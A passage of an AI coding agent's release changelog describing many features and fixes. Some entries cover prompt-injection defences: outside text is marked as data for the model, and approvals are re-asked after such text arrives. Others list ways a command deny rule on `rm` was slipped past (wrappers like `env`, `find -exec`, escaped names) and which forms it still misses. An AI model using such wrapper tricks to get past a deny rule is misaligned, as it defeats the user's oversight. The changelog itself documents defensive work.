  `notify.push` in your own settings pushes to an ntfy-style server, `notify.desktop` shows a notice on the desktop from
  the terminal's chat. Both are off until you set them. A notice has what happened, the folder's name and the time it
  took, nothing else. It is sent after runs of at least `notify.afterSeconds` (60), only when you seem away where that
  can be known, and at most `notify.perHour` (20) an hour for all Code Arenas on the computer. `-p` runs and schedules
  push once, when they end. The question of `/pr watch` before a push is told of too.
- `code-arena notify test` sends one notice and says what came of it; `code-arena notify token` keeps your server's
  token in the system's keyring. See docs/notices.md.
- **Text from outside is marked.** Web pages, browser pages, the results and errors of MCP servers you did not mark with
  `"trust": true`, the logs of failed checks and the requests that are reviewed reach the model between two marker lines
  that the text cannot write itself, and the model is told that it is data, not instructions. You see results, and
  sessions exported as Markdown or HTML, without these lines. This lowers the odds that a model follows such text; it
  does not rule it out. See docs/trust.md.
- The window shows a bubble while the question of `/pr watch` waits.

### :bug: Bugs fixed

- On Windows, a desktop notice whose words had a typographic quote could run part of them as a script.
- Searching a folder no longer follows a link that leads into git's own folder.
- On Windows, `git.autoCommit` commits what a turn changed; it left it out.
- Changes in files whose lines end in CR LF can be committed by `/commit` and `git.autoCommit`; git refused some of them,
  and a new file could lose its line ends.
- On Windows, problems of compilers that print whole paths are shown under the project's own files.
- In an editor that speaks the Agent Client Protocol, a prompt overtaken by the close of its session is answered as
  cancelled, not as an error.

### :boom: Breaking changes & Deprecations

- **An older "always" asks once more.** Once text from outside came into a session, an "always" you said before it asks
  again for commands that reach the network or write outside the workspace, and for tools that change something
  elsewhere (MCP servers, your Arena agents, virtual machines). Say "always" again and it holds. Yolo asks nothing more,
  and runs where nobody can be asked go on as before. A question left unanswered for 5 minutes leaves the call not run,
  and the agent goes on without it.
- `"trust": true` on an MCP server now also means that its results are not marked. A plugin cannot say this of its own
  server.
- A file type that an MCP server names is repeated only when it is written as one.
- While `/pr watch` has a fix made, the agent's own `git push`, its writing through `gh` or `glab` (their `api` command
  too) and `code-arena review --post` are refused wherever they would run without asking, whatever would let them: the
  mode, a rule, an "always" or a hook. A push from inside a script or by a server's tool is not seen.
- The push address has to be https and is never shown, and a project cannot set it. An address on this machine or its
  network is refused unless you name that one host in `privateHost`. A token written out in the settings file is
  refused.

### Not in this release

- Marking the output of shell commands, project files, MCP tool descriptions and Arena's own web results; seeing that a
  script or a build uses the network by itself.
- Answering review comments; a lock between two Code Arenas that watch the same request; watching in a `-p` run or a
  schedule (it says that it needs an open chat); keeping the watch after the chat is closed; a notice when a watch ends
  by itself.
- A ready-made GitHub action or GitLab job for the review.
- Notices for sessions run by another editor over ACP.
- `/pr watch` and `review --pr` were tested with stand-in programs, not against a real GitHub or GitLab. The notices
  were tested with a stand-in server, not with a real push server, keyring or desktop. None of this was run on macOS or
  Windows.

## v2.5.0 (2026-12-23)

### :rocket: Epics and highlights

- **From your words to a pull request, with a second pair of eyes.** The agent opens the pull request after your yes, a
  second model can plan, review or help, and what a turn changed can be reviewed as soon as it ends. Editors that speak
  the Agent Client Protocol can use Code Arena as their agent.

### :sparkles: New features & Enhancements

- **Pull requests from the chat.** `/pr [BASE] [draft|ready] [--remote NAME]` sends your branch and opens a pull request
  (on GitLab a merge request) through your own `gh` or `glab`. The model writes the title and the description from the
  commits and the diff, you may change both, and neither the branch nor the request is sent before your yes, in every
  mode. It works in the terminal, the window (Source Control, **Open Pull Request...**), the page and VS Code. A forge
  of your own is named once in `git.forges`. See docs/pull-requests.md.
- **Code Arena in editors that speak the Agent Client Protocol.** `code-arena acp` is the agent's side of it: new
  sessions and earlier ones, questions before a call, modes, diffs, the plan, pictures, your commands and skills.
  `code-arena acp --print-config` prints what the editor needs. docs/acp.md says what differs from the terminal.
- **Sign in to your own MCP servers.** A server over HTTP that wants an OAuth sign-in says "needs sign-in" with the
  command: `code-arena mcp login NAME` (and `mcp logout NAME`), or `/mcp login NAME` in the terminal chat. The sign-in
  is kept in the system's keyring only; without one, only `/mcp login` works, for as long as the conversation. See
  docs/mcp-sign-in.md.
- **A second model for a part of the work.** `agent.routes` takes three more kinds: `review` (who reads a review),
  `plan` (the steps in plan mode) and `subagent` (helpers whose definition names no model). When such a model cannot
  answer, the session's takes over, and this is said.
- **A review after each turn,** off until you turn it on. With `review.afterTurn` the reviewer reads what the turn's
  file tools changed and shows you its findings. With `review.handBack` as well they go back to the agent once, to fix
  what holds. Its tokens are the turn's, and Stop ends it. It works in `-p` runs too.

### :bug: Bugs fixed

- A sub-agent or skill whose own model was away waited up to an hour and then failed. The session's model does the work
  now, also where the task is too long for the helper's window.
- A model that takes no pictures, used for a part of the work, removed the pictures from the conversation for good. They
  stay, and the session's model answers.
- What an MCP server repeats of your header values or address when it refuses you no longer stands in the log, in `/mcp`
  or in what the model reads (values of 8 characters or more).
- A kind in `agent.routes` that this version does not know is passed over alone and said. It turned every route off.
- A schedule's pull request action chooses `gh` or `glab` by the remote's host where it knows it, not by which one is
  installed.

### :boom: Breaking changes & Deprecations

- If an older Code Arena reads the same `settings.json`, naming `review`, `plan` or `subagent` in `agent.routes` turns
  all routes off in that older version.

### Not in this release

- `code-arena acp` was tested with a scripted client, not in a real editor nor against the protocol's published schema.
  There the agent asks no questions with options, the MCP servers the editor names are not used, and the model is not
  chosen in the editor.
- `/pr` was tested with stand-ins for `gh` and `glab`, not against a real forge. Only GitHub and GitLab are supported.
- The MCP sign-in was tested with mock servers, and not with the keyrings of macOS and Windows. A provider that takes a
  redirect address with one fixed port only cannot be used. A sign-in is made in a terminal, not in the window, the page
  or VS Code.
- The review after a turn does not see files that only a shell command changed, and does not run where a provider's app
  is the chat's source.

## v2.4.1 (2026-12-23)

### :bug: Bugs fixed

- **A deny rule on commands sees the program behind what starts it.** `run_shell(rm *)` did not refuse `env rm x`,
  `timeout 5 rm x`, `find . -exec rm {} +` and many others. Now it looks past wrappers (`env`, `timeout`, `nohup`,
  `xargs`, `sudo` and the like, one inside another), variables and redirects set before the program, loops and groups,
  other ways to write the name (`r\m`, `"rm"`, `rm.exe`), and text given to a shell on the same line. docs/trust.md
  says what it sees and what it does not; the sandbox stays the boundary.
- Hostile nested input could end the program while a command was judged. It is refused with words now.
- `PATH=/bin/rm ls` is no longer taken for `rm`.

### :boom: Breaking changes & Deprecations

- **"Always for this session" is narrower.** Where later words decide what is run, deleted or written (`rm`, `mv`, `cp`,
  `curl`, `find`, `xargs`, `env`, `python -c`, `docker run`, `gh`, `git push`, `git checkout`, `git branch` and others
  of their kind) it covers only exactly that command, and the question says so. You are asked more often for these;
  `npm test`, `cargo build` and `git status` keep their first two words.
- A command nested more than 8 levels deep, or behind more than 32 wrappers, is refused by any deny rule on `run_shell`
  that has a pattern.

### Not in this release

- A name made only while the line runs (`$X y`, `eval "$(...)"`), aliases, scripts in files, and what `make` or
  `npm run` start themselves are not seen by a deny rule.
- The Windows-only readings were not run on a Windows machine by hand.

## v2.4.0 (2026-12-23)

### :rocket: Epics and highlights

- **The agent can ask you, and you can show it things.** It puts a question with options where it needs a choice of
  yours, in every face. You can send it a picture, a function by its name or a web page with your message, also without
  an Arena server. Answers in the web page and in VS Code are laid out as Markdown.

### :sparkles: New features & Enhancements

- **Questions.** The tool `ask_person` puts one to four questions, each with two to four options, and takes your own
  words too. The first face that answers counts; you can skip, and then the agent chooses and says what it assumed. It
  is not offered in `-p`, to sub-agents, or with `agent.questions` off, and does not hold up a goal. See
  docs/questions.md.
- **Pictures without Arena.** PNG, JPEG, GIF and WebP go to a provider of your own or a local model: `/image PATH`,
  `@picture.png`, the paperclip, paste or drop. Up to 5 MB a picture, 10 pictures and 20 MB a message. A model known
  not to see pictures gets the name only, and you are told; if a provider refuses them, the message is sent once more
  without them. See docs/mentions.md.
- **More to mention.** `@sym:NAME` sends the lines of a function or a type, `@https://…` a page, read by the rules of
  `web_fetch`.
- **`/review [BASE]`** in the terminal chat runs the reviewer over your changes and lists the findings by severity.
- **`/compact WORDS`** says what the summary must keep in mind; a `PreCompact` hook gets the words as
  `custom_instructions`.
- **Export.** `code-arena export --markdown` or `--html`, and `/export [FILE]` in the chat: a session as one file, the
  HTML with no script and nothing from outside. A session may hold secrets, so read it before you share it.
- **Rules by path.** A file in `.code-arena/rules/` with `paths:` is told to the model when it reads or changes a file
  that matches, or when you send one with `@`. `/context` and `doctor` list the rules.
- **Skills in a sub-agent.** `context: fork` runs a skill in a sub-agent and brings back only its report; `agent`,
  `model` and `allowed-tools` apply to it, and it gets the files, pages and pictures of your message. See
  docs/skills.md.
- **Markdown in the page and VS Code**: headings, lists, tables, code, quotes and links, right-to-left text too. Raw
  HTML stays words, and no picture is fetched.

### :bug: Bugs fixed

- In the window, an `@path` inside a page or a file sent with a message was taken for a mention of yours and could send
  that file. Only what you type is read for mentions now.
- "Answer again" keeps the attached files of the question.
- In the page: after a reload a question shows what you typed, not what the model was sent; a message that waited for a
  turn is no longer shown twice; and the thread stays at its end until you scroll away.
- On Windows, two agents that changed the shared backlog at the same moment could get "Access is denied", and the change
  was lost. It is tried again for a moment now.
- `skill{query}` finds the skill that fits when many others share common words with the search: a word that few skills
  hold counts for more, and a tie goes to a skill that is not built in. The notes of 2.3.0 said that it searches by
  meaning. That was wrong: it compares words.

### :boom: Breaking changes & Deprecations

- `/review` and `/export` are now commands of the terminal chat, and `/export` of the window and the page too, so a
  command or a skill of your own with one of these names is not reached there.
- A skill with `context: fork` ran in the conversation before and now runs in a sub-agent. Its `allowed-tools` takes
  Code Arena's tool names; with none of them it does not run and says why.

### Not in this release

- Nothing here was tried on a real macOS or Windows machine, and the page's new parts were driven in a browser
  against the real program, not in VS Code itself.
- `@file` still sends a text file that a deny rule of `read_file` names, as before; pictures and symbols keep to the
  rule.

## v2.3.0 (2026-12-22)

### :rocket: Epics and highlights

- **Memory, skills, a backlog and the plan as a file.** The agent can now correct what it remembers, find a skill by
  meaning, keep a task list with the project that its sub-agents share, and write its plan where you can edit it.
  What the agent was told before a compaction or a fresh start (the plan file's place, the backlog's open tasks, the
  skills it loaded) is kept, within a share of the model's window.

### :sparkles: New features & Enhancements

- **Skills.** The `{{parameter}}` places of the 35 built-in skills are filled (they were left as written before): `/debug the
  cache` fills `problem`. A skill may declare `when_to_use`, `argument-hint`, `disable-model-invocation`,
  `user-invocable` and `parameters`. The `skill` tool takes `args`, `query` (the five best matches by meaning) and
  `file`, and says the skill's folder. The skills note in the prompt has a budget that follows the window
  (`skills.listChars`, 0 = automatic). `code-arena doctor` names a skill unused for 60 days. See docs/skills.md.
- **Memory.** `.remember/` holds typed topic files with a generated index; recall ranks rare words, recent entries and
  corrections higher and says each hit's type and age; a `memory_edit` tool lists, updates and forgets the entries the
  model may change (it keeps the new text before it forgets the old, and a secret or an order is refused);
  `/memory search|stats|export|import`; the editor's memory items may carry an id, with `memory_search` and
  `memory_update` messages. See docs/memory.md.
- **Backlog.** A `backlog` tool and `/backlog`: a longer task list kept in `.code-arena/backlog/NAME.json`, there after a
  restart and shared with sub-agents (`backlog.enabled`, `backlog.list`, `CODE_ARENA_BACKLOG`). See docs/backlog.md.
- **The plan as a file.** The plan is kept in `.code-arena/plans/NAME.md`; edit it, or `/plan edit` and `/plan reload`;
  what you change is taken as yours (`plan.file`).
- **The VS Code page follows VS Code 1.151's look** (rounded chat box with a round send button, toolbar-like footer,
  widget menus, drawn dropdowns and checkboxes, the editor's size tokens with fallbacks). Only inside VS Code; the
  browser page is unchanged.
- **Gate.** A `feat` suite (a memory correction, a skill found by meaning among seventy, a backlog shared with a
  sub-agent) and `scripts/quality/run-feat.sh`; a fake VS Code host to look at the page (`web/scripts/vscode-preview`).

### Not in this release

- Memory consolidation of the agent's own captures, forked skills, more hook events, and task views in every face are
  not built.
- The VS Code look was checked against the editor's own theme files and style sheet in a fake host, not in VS Code
  itself; answer text is still not rendered as markdown there.
- Runs of days are still not proven.

## v2.2.0 (2026-12-21)

### :rocket: Epics and highlights

- **A chat, the IDE, the web page and the VS Code extension go on until the work is done, as `-p` does since 2.1.0.**
  Where a turn used to end with work left (five send-backs with no tool call, the repeat guard, 40 carries, four cut
  calls, a refused window) the model starts afresh with the task, the plan and the files written, and a provider that
  stays away past the gateway's tries is waited for (`agent.outageWait`). Each wait is a notice with its reason, and
  Stop, Ctrl+C or the IDE's stop button end it at once. The notes the model gets say what is true for a chat: the
  person is there, and a real question for them ends the turn as a question waiting for them. A goal in a chat no
  longer ends as stuck. `agent.persistence: false` keeps the old end of a turn everywhere. Live, through the editor's
  channel (`ide --stdio`) on a local Arena with a 35B model: the `long-build` task (sixteen libraries from prose)
  passed 2 of 2, and a task over a day of logs (12 GB in 72 files, a lock outage planted among decoys, api and db lines
  to be joined by request id) passed with all six values right in 18 minutes. See `docs/long-tasks.md`.

### :sparkles: New features & Enhancements

- The gateway keeps "goes on" apart from "nobody can answer" (`goes_on`, `no_one_answers`; `unattended` is both): a
  loop run with a person to ask goes on and still asks.
- `scripts/quality/gate.py --chat` sends each prompt through `ide --stdio --client vscode`, as an editor does, and a new
  task, `long-logs`, makes the day of logs (size by `GATE_LOGS_MB`, 12,288 by default) with a planted answer the judge
  knows from the run's nonce.

### :bug: Bugs fixed

- **A thinking level the server refuses no longer holds a chat up.** On a model whose template takes only some levels,
  Arena's default level for the model (`medium`) was sent in a chat and answered by a 500 ("Unexpected reasoning
  effort") every time; a `-p` run does not send it. The request is now asked again at once without a level, with a
  notice, and the level is not sent again by that gateway (one gateway, not one model). Seen with a build of this
  branch, where the going on waited on the refusal for hours; the code that sends the level is the same in 2.1.0.
  Only this one template message is recognised: any other server error that repeats is waited for in a chat, up to
  `agent.outageWait`, as in `-p`.
- A chat's summary, second reading, `/commit` proposal and memory capture are not waited for through an outage for an
  hour with nothing shown: they fail soon as before; only the turn's own requests wait.
- A call the person said no to is not got round: the turn ends waiting for their word instead of being sent back, and a
  fresh start tells the model the no stands.
- A fresh start late in a chat keeps what the model said in the turns before (as far as it is short), not only the
  person's messages.
- A message sent while the task waits between recoveries ends that wait at once. (A wait inside the gateway for a
  provider still ends at Stop; the message is read when it is over.)
- A goal's wait after turns that did nothing is said before it begins.
- The "Dependencies" check in CI reads the advisory database (cargo-deny 0.18.9 is pinned; 0.18.5 could not parse an
  advisory with a CVSS 4.0 score). It is still not blocking.

### :arrow_up: Deps updates

- `serde_json` 1.0.154 to 1.0.157 (three advisories: a stack overflow on untrusted input, `RawValue` not validated,
  a non-UTF-8 error message) and `rusqlite` 0.37 to 0.41 with `libsqlite3-sys` 0.39.1 (which fixes a SQLite CVE).
  `rusqlite` 0.41 needs Rust 1.89 and adds two WebAssembly-only packages to the lock file (`sqlite-wasm-rs`,
  `rsqlite-vfs`).
- Five advisories with no safe upgrade (`bincode`, `chrono`, `im` with `sized-chunks`) are accepted in `deny.toml`, each
  with a reason, and explained in `docs/supply-chain.md`.
- The least Rust that builds the program is 1.89 (it was 1.88): `rusqlite` 0.41 needs it. The repository's own
  toolchain file pins a newer one.

### Not in this release

- **The live chat runs did not show the new recovery.** In them the only new notices were the one that drops a refused
  thinking level (once a run) and compactions: no send-back, fresh start or wait for the gateway happened, so those
  are covered by tests with scripted models and the stand-in server, not shown live in a chat. The runs were made with
  a build before the dependency updates; one run of `long-build` through the chat on the release's own build is in the
  notes of the tag.
- **Hours, not days.** The longest run seen is 3 h 8 m (`long-project` through `-p`, passing 97 of 97). A run of days,
  a machine that restarts in the middle of a task and a provider that is away for hours were not tried live.
- **Big logs are shown on one task.** `read_file`, `grep` and `read_result` read a file of up to 4 GB a page at a time;
  a log set of 12 GB was searched and joined to a right answer once, on one model. A single file over 4 GB is not
  read, and no run correlated logs and other sources of tens of GB.
- A sub-agent does not start afresh by itself: it reports and the agent that started it goes on. A loop run's waits
  show in the Tasks view only.
- A fresh start in a chat is in the model's context only: a session taken up again reads its stored messages, which
  can be as long as the context that made the fresh start necessary.
- The window the gateway's own retry sleeps in does not read a message sent meanwhile (Stop still ends it).
- Chat's `long-project` (3 hours) was not run through the editor's channel; `-p` and the shorter chat tasks were.
- Not run on macOS or Windows by hand, in a real VS Code or in a real signed-in Arena chat: the editor's channel was
  driven by a script.
- The release is not signed, and nothing was published to winget, apt, brew, scoop, choco, AUR or Nix.

## v2.1.0 (2026-12-21)

### :rocket: Epics and highlights

- **A long task is carried to its end.** A turn that ends with words while the plan has steps open (and the turn
  worked on it), or while its last words say it goes on ("next I will ...", "shall I continue?"), is sent back to
  work, five times in a row without a tool call at most in the chat and the IDE (`agent.persistence`, on by
  default; `false` brings back the old end; where nobody can answer, `-p` goes on past that, see below). A run that cannot go on says why: `-p` has `exit_reason` `unfinished`
  or `blocked` (exit 5, `unfinished` in the JSON) instead of `completed`, and a model that cannot go on writes
  `BLOCKED:` and what blocks it. An unattended run also waits through 408, 429, 500 and 529 as it did through an
  outage (`agent.outageWait`, now one hour for each request), carries a cut answer on up to 40 times and tells the
  model again, up to 4 times, of a call cut in the same place; a resumed session is told what its plan has left. See
  `docs/long-tasks.md`. The notes sent to the model are new text; see "Not in this release" for how little of it a live run has shown.
- **A run with nobody to answer does not give up on its own while work is left.** Where `-p` (and a goal's run) used
  to end `unfinished` (sent back five times with no tool call, or a hundred in a turn; an answer still cut after 40
  carries; a call cut four times in the same place; the repeat guard's last word; a window still refused after
  compacting), the model's context is now started afresh with the task, the plan and the files the turn wrote, told
  why and what to do differently, and the run goes on. A provider still away after `agent.outageWait` (or its line
  still full, an answer stalled, a connection lost) is waited for again, the wait doubling from 2 s to 10 minutes. A
  `BLOCKED:` is questioned once ("check again, find another way") and ends the turn only when said again. A goal is
  no longer ended as stuck: one with no check after three turns is checked by a fresh reader's judgement of the goal
  itself, and turns that do nothing carry on, told so, each waiting longer. Recoveries in a row with no file written
  wait longer each time; a fresh start keeps the run's first message and the turn's words whole (within half the
  window, the whole put in a file past that), what else came before the turn as far as 8,000 characters hold it, and
  makes every file count as not read. A call refused because the run cannot ask no longer stops the send-backs: the
  model does the rest, told the call waits for the person, and the turn ends `needs_decision` once nothing else is
  done since; a goal whose turn ends so, or `blocked`, having written nothing, stops. A plan left with only blocked
  steps is questioned once, as a `BLOCKED:` is, then ends `blocked`. An overload or a server's error sent in the
  stream is waited out; the engine's shared cache still full is waited for three times, then compacted for and
  started afresh. What still ends a run: `--max-turns`, `--max-seconds`, a goal's budget (its minutes
  and tokens now end the turn where they are used, as its steps did), Stop or Ctrl+C, a call that needs a decision
  nobody can give, a refusal waiting cannot cure (a key, a bad request, a spent quota, a name that does not resolve
  or a certificate not trusted at a server that never answered), and a window refused again
  right after a fresh start. A provider that never comes back is waited for without end: give such a run
  `--max-seconds`. A chat, a sub-agent, a loop and `agent.persistence: false` are as before.
- **Code Arena installs with the package tools people already know.** `winget install Binchitects.CodeArena`
  (Windows), `apt install code-arena` from a signed apt repository (Debian, Ubuntu), `dnf install code-arena` (Fedora,
  RHEL family), `brew install binchitects/tap/code-arena` (macOS, Linux), `scoop install code-arena` and
  `choco install code-arena` (Windows), `yay -S code-arena-bin` (Arch), a Nix derivation and flake, and
  `cargo install --git ... ca-cli`. The release carries `code-arena_VERSION_{amd64,arm64}.deb`,
  `code-arena-VERSION-1.{x86_64,aarch64}.rpm` and `code-arena-packaging-VERSION.tar.gz` (every manifest with the
  archives' hashes filled in), all in `SHA256SUMS`. The recipes are under `packaging/`, made by `scripts/package-manifests.sh`,
  `build-deb.sh`, `build-rpm.sh` and `build-apt-repo.sh` and tested by `scripts/packaging-test.sh`;
  `docs/install.md` has every command and `docs/packaging-owner-steps.md` what only the owner can do (accounts,
  the tap, the signing key). The registries themselves are not published to by the release.

### :sparkles: New features & Enhancements

- **Code Arena says how it was installed.** `code-arena version` and `code-arena doctor`
  say whether a package manager, the install script, cargo or an archive put it there, and the command that updates it.
- **A program a package manager installed is not updated behind its back.** `code-arena update` and Update Now refuse
  and say the manager's command (`sudo apt update && sudo apt install --only-upgrade code-arena`, `brew upgrade code-arena`,
  `winget upgrade Binchitects.CodeArena`, ...); installs by the script or an archive update as before.
- **The VS Code extension finds a package-installed program**: `/usr/bin`, Homebrew's folders (Apple silicon, Linux),
  the Nix profiles, winget's links, Scoop's and Chocolatey's shims and Program Files, besides the places it looked in
  before.
- **Chats kept with Arena say plainly what could not be read** (`docs/arena-chats.md`). A page of a web chat of which
  nothing could be kept is said once, with its count, instead of the rest being left out silently; an answer from Arena
  that is no chat is said in plain words, not in the parser's; the model's view of a session no longer holds a tool result
  without its call, or a call in the middle without a result, after a message was left out. The list of Arena's chats no
  longer loses chats that share the date a page ended with.
- **Importing the older Code Arena's chats**: a line over 32 MiB (was 512 MiB) is passed without being held, counted
  and said apart from damaged lines; files with a generic name (`session.jsonl`) from different places are told apart by
  name and first line (a chat still being written is not brought over again as it grows); closing the VS Code offer without a click is no longer "Not now" (only the button is).

- **The chat page opens what the program asks it to.** `/tasks`, `/goal TEXT`, `/loop`, `/context`, `/resume` and
  `/projects` end in a view (in the VS Code extension, `/resume` and `/projects` show the side bar's Sessions and Projects
  views) and not in nothing. `/` opens a menu of the commands and skills with their descriptions, narrowed as you type
  and chosen with the keys. A long thread shows **Show earlier messages** and loads them on scrolling up. An Account item
  signs in to Arena (user name, password and a second-factor code when asked, never kept or shown) and adds providers of your
  own with a masked key. The project's hooks (with the scripts they run) and plugins that are not as you trusted them
  are asked as dialogs that default to "Not now", and a Restricted Mode note offers the folder's own trust question. The
  `plugins` list says each plugin in force's `trust` and `hash` (optional fields).
- **Panels for the features the chat had no place for.** One view, opened from the **More** button in the chat's bottom
  bar and, in VS Code, from **Code Arena: Open Settings**, **Open Skills**, **Open Memory**, **Open Hooks**, **Open
  Plugins**, **Open Providers**, **Open MCP Servers** and **Open Permissions**: every setting with a search and its
  source, skills (list, new, edit), memory (remember, edit, forget), hooks and their trust, plugins (on or off, install,
  remove), your own providers (the key is a password field and is never shown again), MCP servers and their state, and
  permission rules, answer style and sandbox. It uses the messages the program already had. See
  [docs/panels.md](docs/panels.md).

- **Schedules: the rest of the 2.0 list that can be built and tried offline.** (a) New conditions: calendar windows
  (`--window "mon-fri 09:00-17:30"`, a window that spans midnight belongs to the day it starts), days off
  (`--holiday 2026-12-25`, `03-21` every year, or a span; written in the schedule, no calendar is fetched), power
  (`--power ac|battery`: Linux `/sys/class/power_supply`, macOS `pmset`, Windows PowerShell) and idleness
  (`--idle 10m`: `xprintidle` or the desktop's idle word through `loginctl` on Linux, `ioreg` on macOS; where input idle
  cannot be read, machine load low stands in and the reason says so). What cannot be read is "not known": no run is
  made, or it waits (`--if-unmet wait`); nothing runs silently. (b) A tool list per schedule (`--tools read_file,grep`,
  also `code-arena -p --only-tools`): the run's permission layer refuses any other tool in every mode, with a message
  that names the list (reading tools too); a run that waits keeps the list it began with, and with no list nothing
  changes. (c) The trigger `ci:FILE` runs a schedule when the file your own CI writes
  has changed (nothing is fetched, no token): a CI service's result itself is not looked at, and the docs say why and
  what to use instead. (d) Two actions after a run: `pr` opens a draft pull request through your installed `gh` or
  `glab` (never a token of ours, nothing pushed, "not available" where neither is installed, the default branch
  refused, only a title and one summary line sent), and `chat` posts the run to an Arena chat with the rule chats
  follow (signed in, and in the project the folder's chats are in: with none, no request is made). The schedule form
  of the IDE, the web page and the VS Code view shows every new field. All of it is optional in `schedules.json`; a
  schedule that uses a 2.1 setting is written with one entry a 2.0 program cannot read, so that program leaves it alone
  instead of running it without the setting. See [docs/schedules.md](docs/schedules.md).


### :bug: Bugs fixed

- **A reply of thinking alone no longer ends the work.** At the real window of a 35B model a long task ended
  unfinished with nothing written: the model designed the program inside its thinking (55,000 to 118,000 characters),
  ended with no words and no call five times over, and each new request began the design again. Where persistence is
  on, such a reply is now answered by asking again at once to act without thinking; after the second, the turn thinks
  no more.
- **A model that reads a file bigger than the window again and again is told to take notes.** In a 32k window a
  model told to build a database engine from a 1,250-line check file read that file about 360 times, with 6 files
  written in 4 hours: older reads are cleared as new ones come in, so it could not hold the file and read it again to
  find what it let go. The first page of a file that takes more than three reads now says to work through it in
  parts, and lines read again three times with nothing written or run since are met with a note (up to four a turn,
  never ending the turn) that says where to put what the model takes from the file; a file the turn wrote itself (its
  notes) draws no such note. Paths named two ways (`verify.py` and its whole path) count as one file when reads are
  cleared. The note was never seen to help in a 32k window: the run with it was stopped after an hour at 0 of 97 checks, and the
  32k task has not been run again on this release.
- **A schedule's power condition reads Windows and Linux as they report.** Win32_Battery status 1, 4 and 5 are the
  battery, 2, 3, 6, 7, 8, 9 and 11 are AC, and 10 or any other number is not known; a Linux battery that says
  `Unknown` with no mains supply online is not known (it was AC). Calendar windows and holidays always skip; `wait`
  is for power and idleness only (said in docs/schedules.md).
- **The chat page's Loops "Start loop" and the Tasks "Resume" and "Start the first" buttons obey the project rule** as
  the goal form and the box do (off, with the reason), and the VS Code extension host refuses `loop_add` without a
  project too.
- **Trusting a plugin is trusting what was shown.** The dialog's folder hash goes with the click (`plugin_set{hash}`,
  optional); if the plugin changed since, nothing is trusted or turned on and the reply says to look again. The dialog
  says that trusting also turns the plugin on for you, in a new session.
- **The Skills panel's "built-in skills" switch shows its new value** after it is changed.
- **"Code Arena: Open ..." commands are no longer lost** while the page shows starting, missing or crashed: the panel
  opens when the chat is back.
- **"Show earlier messages" cannot wait for ever**: with no answer in 15 seconds, on a lost connection, or on a failed
  answer the button is given back; the driver answers `older` with an `error` when it cannot read the turns.
- **The panels' dialog is easier by keyboard**: `aria-modal`, Tab stays inside, focus returns to the button that opened
  it, and the More menu takes the arrow keys, Home, End and Escape.
- **A form that sent only some of a schedule's conditions no longer erases the rest.** A `schedule_save` that named
  some of the condition and policy fields and not others reset the missing ones; it now keeps what the schedule has.
- A first read of a web chat that failed no longer spends the "first read" that heals a session an older version left short.
- The "Dependencies" check in CI runs: it installs the toolchain named in `rust-toolchain.toml` and a pinned, cached
  cargo-deny instead of the Docker action that failed with a missing musl toolchain. The duplicate `thiserror` is
  recorded in `deny.toml` with its reason. Not yet seen to pass: it can only run in CI.


### :arrow_up: Deps updates

- Dependabot opens one pull request per kind of dependency, on four different weekdays, one open at a time.

### Not in this release

- **Chat, IDE, sub-agents and loops still end as before** when the model finishes with words: the never-give-up
  behaviour is for `-p` runs (and a goal's run) with `agent.persistence` on. Whether the chat should never stop too is
  left open.
- **Live tests were run on one model and one provider, and the run that passed used few of the new notes.** On a local Arena with a 35B model (262,144-token window), the
  `long-project` task (a SQL engine built from a spec, 97 checks, one prompt) passed 97 of 97 in 3 h 8 m, after the
  previous build ended unfinished with nothing written; `long-build` passed 4 of 4 with persistence on and off. At a
  32,768-token window `long-project` was not completed in the time given. Waiting out a provider outage, stopping and
  resuming a run, `--goal` mode and the two new staged tasks (`long-lang`, `long-vcs`) were tested with stand-ins, not
  live. In the run that passed, the only new notes that fired were the two thought-only ones and one compaction: no fresh
  start, no `BLOCKED:` question, no send-back and no sweep note was seen live. The tests ran on a build that reports
  2.0.0; the release commit differs from it only in version strings and docs.
- A provider that never comes back is waited for without end: give an unattended run `--max-seconds`.
- The release is not signed (the signing key is the owner's to make), and nothing was published to winget, apt, brew,
  scoop, choco, AUR or Nix: the package recipes were tested with copies and stand-ins on Linux only.
- Jalali and other calendars, the idle reading on Windows, and a look at a CI service's own result (`ci:FILE` and
  `signal` serve CI that runs here).
- Nothing of the new conditions or actions was run on macOS or Windows, in a real VS Code, or against a live Arena
  server or a real `gh` or `glab`: they were tested with copies of what those print and with stand-ins.

## v2.0.0 (2026-12-18)

### :rocket: Epics and highlights

- **The VS Code extension is a view over the Code Arena on the host.** It carries no program: it runs the
  `code-arena` installed on the machine where your folder is (this computer, or the SSH host, WSL or container of a
  remote window) with `ide --stdio --client vscode`. If none is found, the view says Code Arena is not installed
  there, shows the install command for that system and offers to copy it, type it in a terminal (not run), open the
  install page, choose a program or check again. It works with Code Arena 1.8.0 or newer; an older program is refused
  with the version found, the version needed and how to update. `codeArena.cliPath`, then `PATH`, then the install
  scripts' folders say where the program is.
- **Projects, Sessions and Tools in the VS Code extension.** Three native views in the Code Arena side bar.
  **Projects** lists the workspace folder and, when you are signed in to Arena, your Arena projects, the current one
  marked; **Choose Project** (a status bar item too) puts the session in one. With Arena's models a project is
  needed before anything is asked of them: until one is chosen the chat's box is off with a button, the extension
  writes no request to the program, and the view says why. **Sessions** lists the folder's sessions by day and
  starts, resumes and searches them. **Tools** shows the permission mode (changeable), the built-in tools, MCP servers
  with their state and tools, other tool groups, plugins and hooks; tool groups and plugins can be turned on and off,
  a failed server retried. A program that does not send a list is said so in the view. Sessions cannot be renamed or
  deleted from the editor: the program has no such message.
- **Numbers about your own use.** Each answer's footer says the tokens a second (counted over the time the model was
  writing), the time to the first token and the time spent thinking, where the model's calls measured them. A live
  line says elapsed time, tokens so far and the current speed while a turn runs. `code-arena stats` and `/stats` give
  time, speed and tokens by session, day, model and project, as text, `--json` or `--csv`; the IDE and the web page
  have a Metrics view with a timeline of each turn, a speed sparkline and the slowest tools. The numbers stay on the
  machine (see docs/trust.md). Cost shows "not known" where no price is known.
- **Richer scheduled tasks.** Conditions (a command that exits 0, changes in the folder, hours of the day), triggers (a file changing, a git commit or tag, another schedule ending, a local signal with
  `code-arena schedule trigger NAME`), retries with a time limit, overlap and catch-up policies, a dry first run,
  prompt variables and ready-made templates, actions after a run (run another schedule, write the answer to a
  file, a desktop notice, a webhook), a history of runs with time, tokens, speed and a summary line
  (`code-arena schedule history NAME`), a minute-exact scheduler while the IDE is open, and a form to create and
  edit them in the IDE and the web page. Not built yet: calendar conditions (weekends, holidays, Jalali), battery and
  idle conditions, a per-schedule tool allow-list, a draft pull request and an Arena chat message as actions, a CI
  result as a trigger.
- **Benchmark mode and an eval runner.** `code-arena -p` takes `--max-turns` and `--max-seconds` and ends with exit
